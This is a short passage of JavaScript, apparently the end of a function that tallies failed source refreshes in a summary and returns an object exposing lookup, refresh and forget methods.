        } catch {
          summary.failed += 1; // its status says why, and the log line was written where it failed
        }
      }
    }
    return summary;
  }

  return { of: sourcesOf, refreshDue, forget: (key) => statuses.forget(key) };
}
